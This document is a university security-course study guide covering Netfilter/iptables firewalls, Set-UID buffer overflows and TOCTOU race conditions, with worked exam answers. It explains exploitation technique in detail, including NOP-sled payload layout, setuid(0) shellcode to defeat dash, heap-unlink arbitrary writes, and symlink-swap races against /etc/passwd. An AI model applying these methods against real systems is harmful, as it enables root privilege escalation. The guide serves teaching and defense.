**Stateless vs stateful, the key idea.** A **stateless** rule looks at one packet's fields (IP, port, flags) with no memory of anything before it. That makes "let the replies to connections I started back in" awkward, because you'd have to open all the high ports inbound. A **stateful** firewall adds **connection tracking (conntrack)**: it labels each packet by connection state, `NEW`, `ESTABLISHED`, `RELATED`, or `INVALID`, so one clean rule, *allow ESTABLISHED,RELATED*, lets replies back without opening anything else. Even connectionless ICMP and UDP get **pseudo-connections** (a request paired with its reply) with short timeouts, so they fit the same model.

**Netfilter does more than allow/drop.** It can rewrite packets too: **NAT** (change the source or destination IP, SNAT at POST_ROUTING, DNAT at PRE_ROUTING), **load balancing** (the `statistic` module splits incoming connections across several backend servers), and **rate limiting** (the `limit` module caps how many packets per second get through).

Quick recap: Netfilter = five kernel hooks, iptables = the tool that fills them; path decides the hooks; NF_ACCEPT only passes to the next check; stateless judges one packet, stateful judges the connection via conntrack (NEW/ESTABLISHED/RELATED/INVALID); the same engine also does NAT, load balancing and rate limiting.

### C.1.1 How attackers slip past a firewall → how a better design closes it

A firewall *is* the defense, so here the "opening" is a way **around** it, and the countermeasure is a firewall built to close that gap.

| The opening (attacker's chance) | How the attacker uses it | How the better design removes the chance |
| :--- | :--- | :--- |
| Stateless rules must open high ports for return traffic | Send crafted packets straight into those always-open ports | **Stateful conntrack**: allow only `ESTABLISHED,RELATED`, so unsolicited packets to those ports are dropped |
| A reachable service still has its own bugs | Attack the one server the firewall exposes | **Minimize exposure** (open only `192.168.60.5:telnet`) + defense in depth; the firewall shrinks the attack surface, it doesn't patch the app |
| Allowed protocols can carry hidden traffic (**tunneling**) | Smuggle blocked traffic inside permitted HTTP/DNS/ICMP | **Application/proxy firewall** inspects the content, not just the header, and blocks the tunnel |
| Flood traffic can still reach the server | SYN-flood or packet-flood through the firewall | **SYNPROXY** + the **limit module** (rate limiting) cap or absorb the flood at the border |

The theme: a packet filter only sees one header, so attackers abuse **return-traffic holes** and **hide inside allowed protocols**. Closing those needs the firewall to understand **connections** (stateful) and **content** (proxy), plus keep the exposed surface small.

### C.1.2 Picture it

```
Where a packet meets the firewall (Netfilter hooks):

  incoming --> PREROUTING --> [ route? ]
                                |-- for this host --> INPUT   --> local app
                                |-- not for us    --> FORWARD --> POSTROUTING --> out
  local app  --> OUTPUT --> [ route ] --------------------------> POSTROUTING --> out

  At each hook a rule gives a verdict:   ACCEPT  /  DROP
  Stateful match uses the connection:    NEW / ESTABLISHED / RELATED / INVALID
  (stateful = "I only allow replies to connections I already approved")
```

## C.2 Problem Sheet: Worked Answers (`Firewall_ex.pdf`)

**N7.1, What is netfilter and its benefits?** A framework of hooks inside the Linux network stack where kernel modules can inspect, modify, or drop packets. Benefits: no kernel rebuild, packet filtering/NAT/mangling in kernel space, and it is the foundation iptables builds on.

**N7.2, The five IPv4 hooks and their purposes.**
- `NF_INET_PRE_ROUTING`, right after a packet arrives, before routing (used for DNAT).
- `NF_INET_LOCAL_IN`, packets destined for this host (INPUT filtering).
- `NF_INET_FORWARD`, packets routed through this host to another (router filtering).
- `NF_INET_LOCAL_OUT`, packets generated by this host (OUTPUT filtering).
- `NF_INET_POST_ROUTING`, just before transmission, after routing (used for SNAT).

**N7.3, Which hooks does a packet pass?**
1. S→D arriving **at D** (local destination): PRE_ROUTING, LOCAL_IN.
2. S→D arriving **at router R** (forwarded): PRE_ROUTING, FORWARD, POST_ROUTING.
3. Packet **created on S** for D: LOCAL_OUT, POST_ROUTING.

**N7.4, Why build a kernel module to use netfilter hooks?** Packet processing happens in **kernel space**; the hooks live there. A user program cannot register a hook, so you load a kernel module (LKM) that registers the hook function with netfilter.

**N7.5, Complete the HTTP-blocking hook code.**
```c
filterHook.hook = block;                 // our hook function
...
nf_register_hook(&filterHook);           // register it
...
nf_unregister_hook(&filterHook);         // in removeFilter
...
module_init(setUpFilter);
module_exit(removeFilter);
...
iph = ip_hdr(skb);                       // get IP header from skb
...
if (des_ip == in_aton("10.0.2.5") &&     // target server
    ntohs(des_port) == 80) {             // HTTP port
    return NF_DROP;                       // block it
}
```

**N7.6, Best hook for each rule.** Restricting what **comes in** → `LOCAL_IN` (INPUT). Restricting what **goes out** → `LOCAL_OUT` (OUTPUT).

**N7.7, Can netfilter modify packets / other uses?** Yes. Beyond dropping, netfilter does **NAT** (SNAT/DNAT), **mangling** (rewriting TOS/TTL/marks), packet logging, load balancing, and rate limiting.

**N7.8, ICMP echo request sent from this machine; which functions run and in what order?** The packet is locally generated, so it hits **LOCAL_OUT** then **POST_ROUTING**. On LOCAL_OUT: F2 (priority −120) then F3 (priority −100), lower priority first. On POST_ROUTING: F1 (−110). F4 (FORWARD) is **not** invoked (the packet is not forwarded). Order: **F2, F3, F1.**

**N7.9, "NF_ACCEPT means the packet is accepted." True?** Not necessarily. NF_ACCEPT means *this* hook function lets it pass to the **next** function/hook. A later hook (or another registered function) can still DROP it. Acceptance is final only after all hooks are passed.

**N7.10, F1→F2→F3 on one hook.** (1) If F2 returns **NF_ACCEPT**, F3 **is** invoked (accept passes it along the chain). (2) If F2 returns **NF_DROP**, F3 is **not** invoked, the packet is dropped immediately.

**N7.11, iptables chains → netfilter hooks.** (1) filter/INPUT → `LOCAL_IN`. (2) nat/OUTPUT → `LOCAL_OUT`. (3) mangle/POSTROUTING → `POST_ROUTING`.

**N7.12, SYNPROXY, high level.** It is a netfilter target that answers incoming SYNs **on behalf of** the server using SYN cookies. It completes the handshake with the client first; only if the client proves real (sends a valid ACK) does it open the real connection to the server. SYN-flood packets never reach the server's queue.

**N7.13, Benefits of stateful firewalls.** They track connections, so you can write "allow replies to connections we initiated" in one rule instead of fragile port-pair rules. Example: allow outbound web and automatically let the responses back in with `--ctstate ESTABLISHED,RELATED`, without opening all high ports inbound.

**N7.14, Is `ufw` a real firewall?** It is a **front-end**, not a separate firewall. It is a friendlier interface that configures iptables/netfilter underneath, which does the actual filtering.

**N7.15, Accept packets from trusted `192.168.10.0/24`.**
```
iptables -A INPUT -s 192.168.10.0/24 -j ACCEPT
```

**N7.16, Block incoming connections to ports 22, 23, 80, 443 on `10.0.20.5`.**
```
iptables -A INPUT -p tcp -d 10.0.20.5 -m multiport --dports 22,23,80,443 -j DROP
```
(Or four separate `--dport` rules.)

**N7.17, Load-balance UDP:9000 across four machines A, B, C, D (one quarter each).** Use the `statistic` module with `nth`:
```
iptables -A PREROUTING -t nat -p udp --dport 9000 -m statistic --mode nth \
         --every 4 --packet 0 -j DNAT --to-destination A
iptables -A PREROUTING -t nat -p udp --dport 9000 -m statistic --mode nth \
         --every 3 --packet 0 -j DNAT --to-destination B
iptables -A PREROUTING -t nat -p udp --dport 9000 -m statistic --mode nth \
         --every 2 --packet 0 -j DNAT --to-destination C
iptables -A PREROUTING -t nat -p udp --dport 9000 -j DNAT --to-destination D
```
Each rule takes `1/n` of what reaches it (1/4, then 1/3 of the rest, then 1/2, then all), giving an even 25% split.

**N7.18, What do "connections" mean for ICMP and UDP in conntrack?** They are pseudo-connections. For **ICMP**, conntrack pairs an echo request with its reply (matched by id/type) and times out quickly. For **UDP**, it treats a flow of datagrams between the same address/port pair as a connection, kept alive by traffic and expired after an idle timeout.

**N7.19, How long until each conntrack entry times out?** The second number is the remaining time in seconds: TCP ESTABLISHED = **431752 s** (~5 days), UDP = **1 s**, ICMP = **29 s**. These reflect the default long TCP-established timeout versus the short connectionless timeouts.

---

# PART D: BUFFER OVERFLOW (SET-UID)

## D.0 Lab Overview

The lab attacks a Set-UID-root program `stack` that copies attacker input into a fixed stack buffer with `strcpy`, with no bounds check.

- **Task 1, Shellcode.** Understand and run 32-bit and 64-bit shellcode that execs a shell.
- **Task 2, The vulnerable program.** Read `stack.c`; `bof()` overflows `buffer` into the return address.
- **Tasks 3–6, Levels L1–L4.** L1: 32-bit, buffer size known via gdb. L2: 32-bit, size unknown (range given), one payload for all sizes. L3: 64-bit (addresses contain zero bytes that stop `strcpy`). L4: 64-bit with a tiny buffer.
- **Task 7, Defeat dash.** `dash` drops privilege when euid≠uid; prepend `setuid(0)` to the shellcode to restore it.
- **Task 8, Defeat ASLR** by brute force (`brute_force_aslr.sh`).
- **Task 9, Countermeasures**: StackGuard canary and non-executable stack.

Countermeasures turned **off** for the attack: ASLR (`kernel.randomize_va_space=0`), StackGuard (`-fno-stack-protector`), executable stack (`-z execstack`).

## D.1 Learn the Concepts (plain words)

**The stack holds each function's box.** When a function runs it gets a **frame** on the stack: room for its local variables, the saved frame pointer, and, the important part, the **return address**, which records where to carry on once the function finishes. Corrupt that return address and you control where the CPU goes next.

**Two directions that fight.** The stack **grows downward**, each new frame sits at a lower address. But a copy like `strcpy` writes **upward**, from low addresses to high. So when you overflow a local buffer, the spillover runs *upward*, past the buffer, into the saved frame pointer and then the return address sitting just above it.

**The attack in one sentence.** Overflow the buffer so the return address is replaced with an address pointing into bytes you supplied. When the function returns, the CPU jumps there and runs *your* code, the **shellcode**, instead of going back to the caller.

**Two things you must find.** The **offset**: how many bytes from the start of the buffer to the return-address slot (you read this off in gdb; in the lecture example `108 + 4 = 112`). And the **address**: where your shellcode will sit, so you can aim the return address at it.

**The NOP sled makes aiming forgiving.** You rarely know the exact landing address. So you lay a long run of `NOP` instructions (each does nothing) and put the shellcode after it, then aim the return address *somewhere* into that run. Land anywhere in the sled and execution slides down into the shellcode. More sled = more room for error.

**The zero-byte trap.** `strcpy` stops copying at the first zero byte. So neither the return address you write nor the shellcode may contain `0x00`, or the copy ends early and the attack breaks. This is also why **64-bit is harder**: its addresses carry leading zero bytes.

**Set-UID is what makes it dangerous.** The vulnerable program is **Set-UID root**, so it runs with root privilege. Your injected code therefore runs as **root**, that is the privilege escalation. One wrinkle: `dash` (what `/bin/sh` points to) drops privilege when it notices euid ≠ uid, so the shellcode first calls **`setuid(0)`** to grab root back before launching the shell.

**The defenses, and what each one actually stops.**
- **Safer functions** (`strncpy`/`strncat` with a length) stop the overflow at the source, the real cure.
- **ASLR** randomizes the stack base on every run, so a hardcoded return address almost never lands on the shellcode; the attacker is forced to brute-force (the lab loops for ~19 minutes on 32-bit) or leak an address.
- **StackGuard** places a secret **canary** value just before the return address and checks it is unchanged before returning. An overflow smashes the canary on its way to the return address, the check fails, and the program aborts.
- **Non-executable stack (NX)** marks the stack as data-only, so even injected shellcode won't run. It is beaten only by *reusing existing code* instead of injecting new code, the **return-to-libc** attack.

Quick recap: overflow writes upward into the return address; point it (via a NOP sled) at your shellcode; avoid zero bytes; Set-UID root makes the shellcode run as root (setuid(0) beats dash); safe functions cure it, ASLR/StackGuard/NX each block a different part of the attack.

### D.1.1 The attacker's opening → how the defense closes it

Each step of the attack needs one thing to be true. Each countermeasure makes one of those things false, so they attack **different steps**, and stacking them is strong.

| The opening the attacker needs | The attack step it enables | How the countermeasure removes it |
| :--- | :--- | :--- |
| A copy with no length limit (`strcpy`) + attacker-controlled input | Overflow the buffer at all | **Safe functions** (`strncpy` with a length) / bounds checks, the overflow never happens (the real cure) |
| The shellcode's address is predictable | Hardcode a return address that lands on the shellcode | **ASLR** randomizes the stack each run, so the guess almost always misses |
| The return address can be overwritten undetected | Replace it and have the CPU jump on `return` | **StackGuard** canary sits before it; the overflow smashes the canary, the check fails, the program aborts before returning |
| The stack is executable | Run injected shellcode placed on the stack | **NX** marks the stack non-executable; injected code won't run (attacker must fall back to **return-to-libc**, reusing existing code) |
| The program runs as root (Set-UID) | The shellcode's actions carry root privilege | **Least privilege** / drop privileges narrows the damage, but note it can't *stop* the overflow, since shellcode can call `setuid(0)` back |

The theme: the attack is a chain, overflow → aim → jump → execute → with privilege. Break **any** link and the exploit fails, which is why ASLR + StackGuard + NX together are hard to beat.

### D.1.2 Picture it

```
Stack during the overflow (addresses grow DOWN, strcpy writes UP):

  high address
    +----------------------+
    |   return address     |  <-- overwrite with address of the NOP sled
    +----------------------+
    |   saved frame ptr    |
    +----------------------+
    |                      |  \
    |   NOP NOP ... NOP    |   |  our input, copied in by strcpy
    |   shellcode          |   |  (runs execve("/bin/sh"); setuid(0) first
    |   buffer[ ] start    |  /   to keep root before dash drops it)
    +----------------------+
  low address

  strcpy copies UP past the buffer end into the return slot.
  The jump target only has to land somewhere in the NOP sled.
  Offset example from the lab: 108 bytes of buffer + 4 = 112 to reach the return.
```

## D.2 Problem Sheet: Worked Answers (`Buffer_Overflow_ex.pdf`)

**S4.1, How are the addresses of `a` and `x` decided?** Both are on the stack, addressed **relative to the frame pointer** (`$ebp`). At runtime the frame pointer is set on entry to `foo`, and `a` and `x` are at fixed offsets from it (e.g. `ebp+8`, `ebp-4`). The absolute address is only known at runtime because it depends on where the stack frame lands.

**S4.2, Memory segments of each variable.**
- `i` (global, initialized) → **data** segment.
- `ptr` (local pointer) → **stack**; the block it points to (from `malloc`) → **heap**.
- `buf[1024]` (local) → **stack**.
- `j` (local) → **stack**.
- `y` (static) → **BSS** (static, uninitialized → zero-initialized data).

**S4.3, Stack frame for `bof` (`char buffer[24]`).** From high to low address: function **arguments** (`str`), **return address**, **saved `$ebp`** (frame pointer), then the local **`buffer[24]`** below them. `strcpy` writes from `buffer` upward toward the saved ebp and return address.
```
 high addr
 +-------------------+
 |  str (argument)   |
 +-------------------+
 |  return address   |  <- overwrite target
 +-------------------+
 |  saved ebp        |
 +-------------------+
 |  buffer[24]       |  <- strcpy writes upward from here
 +-------------------+
 low addr
```

**S4.4, Proposal: grow the stack upward so the buffer sits above the return address.** It does not fix the problem. If the stack grows the other way, the **return address of the caller** (and saved state higher up) is still above the buffer in the copy direction, so an overflow still reaches a return address, just a different frame's. It also breaks every existing calling convention. The flaw is the unchecked copy, not the growth direction.

**S4.5, "The jump happens when `strcpy` returns, not when `foo` returns." True?** **False.** `strcpy` only writes the bytes; the corrupted return address belongs to the vulnerable function's frame. The jump to injected code happens when **`bof`/`foo` returns**, using the overwritten return address, not when `strcpy` returns.

**S4.6, Is the malloc-based fix safe?** No. The buffer moved to the **heap**, but `strcpy(buffer, str)` still copies without a length check. It overflows the heap allocation, a heap buffer overflow, so the fix is unsafe. The real fix is to bound the copy (`strncpy` with `size`).

**S4.7, Why do some return addresses work and some not (buffer at `0xbffff180`)?** A return address works only if it lands **inside the NOP sled / shellcode region** that sits above the buffer, so execution slides into the shellcode. Addresses that fall before the sled or past the shellcode point at garbage and crash. The working ones (`...250, ...280, ...310`) land in the valid injected region; `...300` and `...400` miss it (e.g. hit a zero byte boundary or land outside the sled).

**S4.8, Attack string (buffer at `0xAABB0010`, return address at `0xAABB0050`).** The distance from buffer start to the return-address slot is `0x50 − 0x10 = 0x40 = 64` bytes. So the return address occupies bytes 64–67 of the input. Layout:
- Bytes 0–63: filler (NOPs).
- Bytes 64–67: the new return address, point it above the shellcode, e.g. `0xAABB0054` or higher (just past the slot, into the NOP sled).
- Bytes 68…: NOP sled + shellcode.

**The trap**: the return address value must not contain a zero byte and must point to a valid, reachable address; also the shellcode must be placed **after** the return-address slot (there is not enough room in the 24/64 bytes below). Put the shellcode after offset 68 and aim the return address into the sled leading to it.

**S4.9, Heap overflow via linked-list unlink (return address at `0xBBFFAACC`).** You cannot reach the stack by overflowing the heap buffer, but you can corrupt node `p`'s `next`/`pre` pointers. The unlink does `q = p->pre; q->next = p->next;`, i.e. it writes `p->next` to the address `p->pre + offset(next)`. This is an **arbitrary write**: set
- `p->pre` so that `p->pre + offset_of_next` = `0xBBFFAACC` (the return-address slot), and
- `p->next` = the address of your injected shellcode.

When the OS unlinks `p`, it writes the shellcode address into the return-address field. On return, control jumps to your code. (Overflow `buffer` to overwrite the adjacent `p.next` and `p.pre` fields in the heap.)

**S4.10, Same, but Node gains a leading `int value`.** Now `next` is at offset 4 and `pre` at offset 8 inside the node, and `p` points 4 bytes below `next`. Redo the arithmetic with the new offsets: set `p->pre` so that `p->pre + offset_of_next(=4)` equals `0xBBFFAACC`, and set `p->next` to the shellcode address. The idea is identical; only the field offsets shift by 4 because of the added `value` field.

**S4.11, Why does ASLR make buffer overflow harder?** ASLR randomizes the stack (and heap/library) base each run, so the **address of the injected shellcode changes every execution**. A hardcoded return address rarely points to the shellcode, so the attack fails most of the time, the attacker must guess or brute-force the address.

**S4.12, How does the shellcode get `"/bin/sh"`'s address without hardcoding it?** It pushes the string onto the **stack at runtime** and reads the stack pointer, or uses a `call`/`jmp` trick: a `call` right before the string pushes the string's address (the return address) onto the stack, and the code pops it. Either way the address is computed from the current stack pointer at runtime, so it works regardless of where the stack lands (ASLR-proof).

**S4.13, Smallest value usable in the return-address field (for S4.8).** The return address must point at or above the start of the NOP sled that leads to the shellcode. The **smallest** safe value is the address of the **first NOP of the sled** (the lowest address from which sliding still reaches the shellcode), anything smaller lands below the sled in filler/garbage and fails. In S4.8 that is roughly the buffer start plus the filler, e.g. just above `0xAABB0050`.

**S4.14, One payload for unknown buffer size X (20–100), buffer at `0xAABBCC10`, end-to-retaddr distance = 8.** The return-address slot is at `buffer_end + 8`, and `buffer_end = 0xAABBCC10 + X` with X unknown. Trick: **fill the whole payload with copies of the return address** across the region where the slot could be, so wherever it lands it is overwritten with the right value. Then put a long **NOP sled** before the shellcode so any of those return addresses jumps into the sled.
- Fill bytes with the 4-byte return address repeated (covering offsets for all X in 20–100 plus the 8).
- Choose the return address to point high into the NOP sled (e.g. `0xAABBCC10 + 120`), above the largest possible buffer end.
- Place the shellcode at the very end, reached by the sled.

One payload works because the repeated return address covers every possible slot position, and the sled absorbs the uncertainty in where control lands.

---

# PART E: RACE CONDITIONS

## E.0 Lab Overview

The lab attacks a Set-UID-root program `vulp` with a TOCTOU flaw: it calls `access()` to check the **real** user may write a file, then `fopen()`s it and writes, a check-then-use gap.

- **Task 1, Choose target.** `/etc/passwd` (add a root-equivalent line).
- **Task 2, Attack.** 2.A slow the victim (`vulp_sleep.c`) to widen the window; 2.B the real attack races a loop that flips `/tmp/XYZ` between a normal file and a symlink to `/etc/passwd`; 2.C an improved attack using atomic `renameat2(RENAME_EXCHANGE)` so the swap never leaves a vulnerable in-between state.
- **Task 3, Countermeasures.** 3.A least privilege: drop to the real UID around the file access (`seteuid`); 3.B Ubuntu's built-in `fs.protected_symlinks`.

## E.1 Learn the Concepts (plain words)

**What a race condition is.** Two things run at the same time and the result depends on **who gets there first**. When a privileged program has one, the attacker can tip the timing to change what the program does.

**TOCTOU: the gap between check and use.** The program **checks** something ("may this user write this file?") and then **uses** it ("open the file and write"). Between those two steps there is a tiny gap. If what the *name* points to can change inside that gap, the check and the use end up landing on **two different files**. That's Time-Of-Check To Time-Of-Use.

**Why the Set-UID program gets tricked.** The program runs as **root** (effective UID 0) but is meant to act for a normal user. So it calls `access()` to check the **real** user's permission on `/tmp/X`, then calls `open()`, which uses the **root effective UID**. The attacker's move: swap `/tmp/X` *after* the check but *before* the open. Now `access()` saw a file the user owns (so it passed), while `open()`, running as root, opens whatever the name points to *now*.

**The symlink swap.** A **symbolic link** is a little file that points at another file. The attacker flips `/tmp/X` back and forth: point it at a file they own (to pass `access()`), then at a link to `/etc/passwd` (so the root `open()` writes there). The write appends a line to `/etc/passwd` that creates a root-level user, instant root login.

**Why it's a "race", and how to win it.** The gap is microscopic, so a single attempt almost never lands at the right instant. So the attacker runs the **victim in a loop** and the **swap in a loop** at the same time. On a multi-core machine the two instruction streams interleave, and sooner or later the order lines up as `A1, V1, A2, V2`, the victim opens `/etc/passwd`. You only have to win **once**.

**The attack has its own race.** The obvious way to flip the symlink is `unlink("/tmp/XYZ")` then `symlink(target, "/tmp/XYZ")`, but between those two calls the name **doesn't exist**. Another process (including root) can create a file at `/tmp/XYZ` in that gap, and because `/tmp` has the **sticky bit**, the attacker then can't `unlink` a file it doesn't own, the loop stalls. The fix is to make the attacker's swap atomic too: `renameat2(old, new, RENAME_EXCHANGE)` swaps the two names in a single step, so `/tmp/XYZ` is never missing and nothing can wedge into the gap. This is the mirror image of the defense, both sides of a TOCTOU fight want atomicity, the attacker to make the swap reliable, the defender to remove the window.

**The fixes, by idea.**
- **Atomic operation**, do check and use as one uninterruptible step, so there is no gap to exploit (e.g. `open(..., O_CREAT | O_EXCL)`, which refuses if the file already exists).
- **Repeat the check**, do check-and-use several times and compare that it is still the same file (same inode). Now the attacker must win the race *many times in a row*, which is far less likely.
- **Sticky symlink protection**, the kernel refuses to follow a symlink in a world-writable sticky directory (like `/tmp`) unless the link's owner matches the follower or the directory owner. So a root program won't follow a link the attacker created.
- **Least privilege**, drop root right around the file access (`seteuid` to the real user), then restore it after. Even if the attacker wins the swap, the `open()` runs as the normal user, so `/etc/passwd` stays denied. This closes the *consequence*, not the window.

**Why least privilege does *not* fix buffer overflow (a favourite exam question).** Dropping privilege before a vulnerable function doesn't help there, because injected shellcode can simply call `setuid(0)` itself to take privilege back, or run whatever it likes. Least privilege closes a **timing window**; it cannot undo code you have already injected into the control flow.

Quick recap: TOCTOU = the file a name points to changes between the `access()` check and the `open()` use; a root Set-UID program checks as the user but opens as root; the attacker loop-swaps a symlink to win the race once; fix it by removing the gap (atomic), repeating the check, blocking symlink-follow, or dropping privilege, and that last one does not transfer to buffer overflow.

### E.1.1 The attacker's opening → how the defense closes it

The attack needs four things to line up. Each countermeasure knocks out a different one.

| The opening the attacker needs | How the attacker uses it | How the countermeasure removes it |
| :--- | :--- | :--- |
| A gap between the check and the use | Swap the file inside that gap | **Atomic operation** (`open` with `O_CREAT|O_EXCL`): check and use are one step, so there is no gap |
| The name is re-resolved, not the file | Point the same name at a different file (symlink) | Operate on the **file descriptor** (check and use the *same open file*), so the name can't be redirected |
| `/tmp` is world-writable, so links are easy to plant | Create and flip the symlink freely | **Sticky symlink protection**: the kernel won't follow a symlink in `/tmp` unless its owner matches, root won't follow the attacker's link |
| One race is easy to win by looping | Loop the swap until the timing hits once | **Repeat check-and-use** and compare inodes; now the attacker must win *several* races in a row, far less likely |
| The program holds root while it opens | The root `open()` writes the protected file | **Least privilege**: drop to the real user around the access, so even a won race opens as a normal user and is denied |

The theme: the attack is *check as the user, use as root, with a swap in between*. Defenses either **delete the in-between** (atomic, fd-based), **block the swap** (sticky protection), **make winning repeatedly unlikely** (repeat check), or **remove the prize** (least privilege). Unlike buffer overflow, here least privilege genuinely works, because there is no injected code that can grab privilege back.

### E.1.2 Picture it

```
TOCTOU race (check and use are two steps, not one):

  time ------------------------------------------------>
  root program:   access("/tmp/X") ........... open("/tmp/X")
                  (CHECK: may the user?)        (USE: opens as root)
  attacker:                  \__ swap the name __/
                                /tmp/X  ->  symlink to /etc/passwd

  Check sees the user's own real file  -> passes.
  Open happens on /etc/passwd          -> root writes where it must not.

  Fix: make check+use ONE atomic step (open with O_CREAT|O_EXCL, then
  check the fd), or drop privilege (seteuid) so the open has no root power.
```

## E.2 Problem Sheet: Worked Answers (`Race_Condition_ex.pdf`)

**S7.1, `access("/etc/passwd",W_OK)` then `open("/tmp/X")`. Race condition?** This is the classic check-then-use pattern, but note the **check and the use target different paths** (`/etc/passwd` vs `/tmp/X`). The intended check is "does the real user have write permission", and there is a TOCTOU risk if the checked path can change between check and open. Yes, it has the vulnerable pattern; the file named at check time can differ from the file opened at use time.

**S7.2, `faccess(fd,…)` on an already-open fd. Race?** **No.** The check is done on the **file descriptor**, which refers to the exact file that was opened, it cannot be swapped by renaming or symlinking a path. Binding the check to the fd (not the path) closes the TOCTOU window.

**S7.3, How many races must the attacker win?** **Two.** The program does `access`+`open` twice (for `fd1` and `fd2`) and then checks they are the same file. The attacker must make both `open`s hit the protected file while both `access` checks pass, i.e. win the swap race at both check-use windows.

**S7.4, Is `open()`'s internal check-then-use a race?** No. Inside `open()` the permission check and the file open happen **atomically in the kernel** on the same inode; nothing in user space can swap the file mid-call. The race only exists when the check and use are **separate** system calls in user space.

**S7.5, Use least-privilege to defeat buffer overflow too?** No. Dropping privilege before the vulnerable function does not help: the buffer overflow **hijacks control flow** and can call `setuid(0)` itself (as in the dash-countermeasure task) to regain privilege, or simply run code. Least privilege closes the race window but cannot stop injected code from re-escalating. The defenses differ (bounds checking, canaries, NX, ASLR).

**S7.6, `stat("/tmp/XYZ")` by path then compare owner. Race?** Yes. `fopen` opens the path, then `stat` re-resolves the **path** separately. Between the `fopen` and the `stat` (or between `stat` and the write) the attacker can swap `/tmp/XYZ` via symlink, so the owner check inspects a different file than the one written. Exploit: loop-swap `/tmp/XYZ` between a file you own (passes the owner check) and a symlink to a target file so the write hits the target.

**S7.7, `fstat(fileno(fp))` version. Race?** **No.** `fstat` checks the owner of the **open file descriptor**, the same file `fopen` opened. The write also uses that fd. Because check and use share one fd, the path cannot be swapped underneath, no race.

**S7.8, Why not solve it by locking the file during the window?** File locks in Unix are **advisory**, not mandatory, the attacker's process can ignore them and rename/symlink the path anyway. Also you would have to lock the file before you can safely open it, which is the same chicken-and-egg problem. Locking does not prevent the path from being re-pointed, so it does not close the TOCTOU gap.

**S7.9, `open` then `access` on the same filename (lines 2–3). Race? Where is the window?** Yes. Line 2 opens the file (getting `fd`), line 3 calls `access(filename, …)` which **re-resolves the path**. The window is **between line 2 and line 3**: swap `filename` to a symlink pointing at a file you may write, so `access` (which uses real UID) passes, while `fd` still refers to the protected file opened at line 2, then `write_to_file(fd)` writes to the protected file. Exploit by racing a symlink swap in that gap.

**S7.10, Fix with least privilege.**
```c
uid_t real_uid = getuid();
seteuid(real_uid);                 // drop root privilege to the real user
if (access("/tmp/XYZ", W_OK) == ACCESS_ALLOWED) {
    f = open("/tmp/XYZ", O_WRITE);
    write_to_file(f);
} else {
    fprintf(stderr, "Permission denied\n");
}
seteuid(0);                        // restore if the program still needs root
```
Now the `open` runs with the **real** user's privilege, so even if the attacker swaps in a symlink to `/etc/passwd`, the open is denied, the privilege that made the race dangerous is gone during the file access. (The `access()` check becomes redundant once privilege is dropped.)

---

## How to use this guide in the exam

- Each problem sheet maps one-to-one to a lecture and a lab. If a question quotes code, it is almost always from the lab's vulnerable program.
- For "write a code snippet" questions (ARP spoofing, TCP spoofing, iptables, the fix), memorize the **shape** of the answer, not the exact bytes, the markers want the right fields in the right places.
- For "is this a race / is this safe / true or false" questions, name the **pattern** (TOCTOU, unchecked copy, path-vs-fd, stateless-vs-stateful) and say why in one sentence.
